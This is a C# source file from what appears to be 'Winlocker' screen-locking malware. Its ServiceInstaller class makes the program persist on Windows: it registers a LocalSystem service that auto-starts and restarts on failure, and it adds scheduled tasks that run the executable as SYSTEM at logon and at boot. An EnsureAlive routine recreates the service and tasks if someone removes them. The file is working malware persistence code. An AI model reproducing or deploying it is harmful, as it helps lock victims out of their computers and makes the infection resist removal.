using System.ServiceProcess;

namespace Winlocker;

internal static class ServiceInstaller
{
    public static void Install()
    {
        var sc = Shell.Run("sc.exe", $"create {Config.SvcName} binPath= \"{Config.ExePath}\" start= auto obj= \"LocalSystem\"");
        Logger.Write($"sc create rc={sc.exit} {sc.stderr}");
        Shell.RunQuiet("sc.exe", $"failure {Config.SvcName} reset= 0 actions= restart/1000/restart/1000/restart/1000");
        Shell.RunQuiet("sc.exe", $"start {Config.SvcName}");
        Shell.RunQuiet("schtasks", $"/create /sc onlogon /tn \"{Config.TaskOnLogon}\" /tr \"{Config.ExePath}\" /rl highest /ru \"SYSTEM\" /f");
        Shell.RunQuiet("schtasks", $"/create /sc onstart /tn \"{Config.TaskOnStart}\" /tr \"{Config.ExePath}\" /rl highest /ru \"SYSTEM\" /f");
        Logger.Write("service + tasks installed");
    }

    public static void Uninstall()
    {
        Shell.RunQuiet("sc.exe", $"stop {Config.SvcName}");
        Shell.RunQuiet("sc.exe", $"delete {Config.SvcName}");
        Shell.RunQuiet("schtasks", $"/delete /tn \"{Config.TaskOnLogon}\" /f");
        Shell.RunQuiet("schtasks", $"/delete /tn \"{Config.TaskOnStart}\" /f");
        Logger.Write("service + tasks removed");
    }

    public static void EnsureAlive()
    {
        try
        {
            using var sc = new ServiceController(Config.SvcName);
            if (sc.Status != ServiceControllerStatus.Running)
                sc.Start();
        }
        catch { }
        var t = Shell.Run("schtasks", $"/query /tn \"{Config.TaskOnLogon}\"");
        if (t.exit != 0)
            Shell.RunQuiet("schtasks", $"/create /sc onlogon /tn \"{Config.TaskOnLogon}\" /tr \"{Config.ExePath}\" /rl highest /ru \"SYSTEM\" /f");
        var t2 = Shell.Run("schtasks", $"/query /tn \"{Config.TaskOnStart}\"");
        if (t2.exit != 0)
            Shell.RunQuiet("schtasks", $"/create /sc onstart /tn \"{Config.TaskOnStart}\" /tr \"{Config.ExePath}\" /rl highest /ru \"SYSTEM\" /f");
    }
}
